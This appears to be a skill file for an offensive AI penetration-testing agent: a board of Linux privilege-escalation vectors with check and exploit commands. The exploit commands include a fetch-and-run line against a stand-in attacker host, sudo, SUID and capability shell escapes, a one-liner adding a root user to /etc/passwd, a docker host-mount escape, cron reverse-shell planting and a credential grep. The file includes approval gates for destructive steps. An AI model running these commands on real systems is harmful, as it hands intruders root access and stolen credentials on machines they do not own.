---
name: privesc-linux
description: "Linux privilege escalation board with exploitation steps: sudo/GTFOBins, SUID/SGID, capabilities, cron/timers, writable services & PATH, dangerous groups (docker/lxd/disk), NFS no_root_squash, creds in files, SSH keys, PwnKit/polkit, kernel exploits, container escape. Invoke on a Linux foothold during privesc. Work vectors backed by a confirmed capability (run capability-matrix first) and prove root by effect."
phase: privesc
offensive: true
tags: [privesc, linux, post-exploitation, gtfobins, suid, sudo]
---

# Linux privilege escalation — board + how to exploit each

Run `capability-matrix` first. Work the rows whose capability is green, cheapest
and least destructive first (sudo/SUID/caps before kernel exploits). Prove root
with an **effect** (`id` → uid=0, read a root-only file, spawn a SUID shell), not
an exit code. Record the winning vector as a finding with a `verify_cmd`.

## Quick automated sweep (triage, then verify by hand)

```bash
# linpeas if you can stage it; otherwise the manual checks below.
curl -s ATTACKER/linpeas.sh | sh 2>/dev/null   # only if egress + exec are green
id; sudo -n -l 2>/dev/null; uname -a
```

## Board

| # | Vector | Check | Win condition | Exploit |
| --- | --- | --- | --- | --- |
| 1 | sudo NOPASSWD | `sudo -l` | a binary you can run as root | map it on **GTFOBins** (`sudo` section): e.g. `sudo less /etc/shadow`, `sudo vim -c ':!/bin/sh'`, `sudo awk 'BEGIN{system("/bin/sh")}'` |
| 2 | SUID root | `find / -perm -4000 -type f 2>/dev/null` | a GTFOBins SUID binary | `./binary` per GTFOBins SUID entry (e.g. `find . -exec /bin/sh -p \; -quit`, `bash -p`, `cp`→overwrite) |
| 3 | SGID | `find / -perm -2000 -type f 2>/dev/null` | writable-group abuse | group-owned file write / GTFOBins |
| 4 | capabilities | `getcap -r / 2>/dev/null` | `cap_setuid+ep` | `./python -c 'import os;os.setuid(0);os.system("/bin/sh")'` (for a cap_setuid python) |
| 5 | sudo + PATH / LD_PRELOAD | `sudo -l` (env_keep) | relative binary or `LD_PRELOAD` kept | hijack the PATH binary, or `sudo LD_PRELOAD=/tmp/x.so cmd` |
| 6 | cron (writable script) | `cat /etc/crontab /etc/cron.*/* 2>/dev/null; ls -la` | a root cron runs a file you can write | append a reverse shell / SUID copy; wait the interval |
| 7 | systemd timer/service | `systemctl list-timers --all; systemctl cat <unit>` | writable unit or ExecStart target | edit the unit/script root runs |
| 8 | wildcard injection | cron/script using `tar`/`rsync`/`chown`/`7z *` | checkpoint/`--` args | plant `--checkpoint=1 --checkpoint-action=exec=sh x.sh` files |
| 9 | writable /etc/passwd | `ls -l /etc/passwd` | world/owner writable | add a root user: `echo 'r:$(openssl passwd -1 p):0:0::/root:/bin/bash' >> /etc/passwd` |
| 10 | dangerous groups | `id` | docker/lxd/disk/shadow/backup | docker: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh`; lxd: privileged container mount; disk: `debugfs /dev/sdaN` |
| 11 | NFS no_root_squash | `showmount -e HOST`; `cat /etc/exports` | `no_root_squash` export | mount it as root on your box, drop a SUID bash into it |
| 12 | creds in files | `grep -riaE 'password|passwd|token|api[_-]?key|secret' ~ /var/www /opt /srv /etc 2>/dev/null` | plaintext creds | reuse for su / ssh / services |
| 13 | SSH keys / history | `find / -name 'id_*' -o -name authorized_keys 2>/dev/null; cat ~/.*history` | a usable key or a typed password | ssh as the higher user |
| 14 | PwnKit (polkit) | `pkexec --version` | pkexec present, patch < 0.120 | CVE-2021-4034 exploit |
| 15 | kernel exploit | `uname -r`; `searchsploit linux kernel <ver>` or LES | public local exploit | compile+run (gate: kernel exploit = `PENDIENTE`, can crash) |
| 16 | container escape | `cat /proc/1/cgroup; ls -la /.dockerenv` | privileged container / exposed socket | mount host, abuse `/var/run/docker.sock`, release_agent |

## Discipline

- One vector at a time; if a channel/transport fails, climb a rung — do not retry
  the same rung with a different port.
- Destructive steps (kernel exploit, writing to the target, uploading a binary)
  need an approval gate; mark the intent pending and stop.
- A vector you tried and that failed goes to dead-ends with the reason, so you do
  not re-run it. Record the one that worked as a finding: effect = `id` output
  showing uid=0, verify_cmd = `id`.
